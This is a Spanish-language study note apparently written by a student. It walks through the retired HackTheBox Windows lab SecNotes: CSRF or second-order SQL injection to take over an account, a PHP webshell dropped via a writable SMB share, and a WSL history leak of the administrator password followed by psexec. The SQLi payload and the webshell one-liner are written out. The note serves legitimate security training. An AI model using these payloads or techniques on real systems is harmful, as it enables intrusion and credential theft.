---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/SecNotes"
formato: máquina
leido: 
aliases:
  - HTB SecNotes
  - SecNotes
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-secnotes

## De qué va

Máquina **SecNotes** de HackTheBox (Windows, Media, retirada). Cadena **web → SYSTEM**: dos caminos al mismo robo de cuenta (**CSRF** o **SQLi de segundo orden**), un share SMB escribible que es el `wwwroot`, y un privesc por **WSL** donde el history guarda la pass del admin.

## Cadena en una línea

app PHP → **CSRF** en cambio de pass (sin pass actual, vía formulario de contacto a `tyler`) **o** **SQLi de segundo orden** en el registro → cuenta de `tyler` con creds SMB → share `\\...\new-site` escribible = `wwwroot` del 8808 → **webshell** PHP → reverse shell `tyler` → **WSL** (`bash.exe`) → root del subsistema → `history` tiene la pass del `Administrator` del dominio → `psexec` → `SYSTEM`.

## Foothold — CSRF o SQLi de 2º orden → SMB webshell

> **Técnica:** [[MOC - CSRF]] · [[CSRF - matriz de referencia]] · [[SQLi de segundo orden]] · [[MOC - File upload]]
>
> 1. **Camino A (CSRF):** el cambio de pass no pide la actual y no hay token. Convierto el POST a GET y pego la URL en el formulario de contacto que va a `tyler`; la abre → `tyler:newpassword`.
> 2. **Camino B (SQLi 2º orden):** registro usuario `hacker' or 0=0 #"`; al loguear con ese nombre, la query devuelve el primer usuario (`tyler`). Igual resultado.
> 3. Nota de `tyler` → creds SMB. `smbclient //.../new-site` es **escribible** y es el `wwwroot` del 8808. Subo `<?php echo shell_exec($_GET['cmd']); ?>`.
> 4. **Confirma:** webshell → reverse shell Nishang como `secnotes\tyler`; `user.txt`.

^foothold

## Root — WSL y history

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[WSL - abuso del subsistema Linux]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] (history)
>
> 1. En `C:\` hay `Ubuntu.zip` y `bash.lnk` → **WSL** instalado. `where /R c:\windows bash.exe` lo localiza.
> 2. `bash.exe` → entro al subsistema **como root de WSL**. `history` guarda un comando con la pass del `secnotes\administrator`: `u6!4ZwgwOM#^OBf#Nwnh`.
> 3. **Confirma:** `psexec secnotes/administrator:...@...` → `NT AUTHORITY\SYSTEM`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[CSRF - matriz de referencia]] · [[SQLi de segundo orden]] · [[WSL - abuso del subsistema Linux]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-secnotes`)
- [ ] Candidato a zettel: **SQLi de segundo orden** — el payload se almacena en el registro y se dispara al loguear (distinto de la SQLi directa). Enlace naranja arriba.
- [ ] Candidato a zettel: **WSL como superficie de privesc** (`bash.exe` entra como root del subsistema; revisar `history`). Enlace naranja arriba.

## Notas

Dos joyas web + una de post. El foothold tiene **dos vectores independientes** al mismo fin (CSRF por falta de token + sin validar pass actual; o SQLi de 2º orden) — útil para entender que una vuln no es "la" solución. El privesc es el patrón **WSL**: el history del subsistema Linux es un cofre de credenciales que la gente olvida.
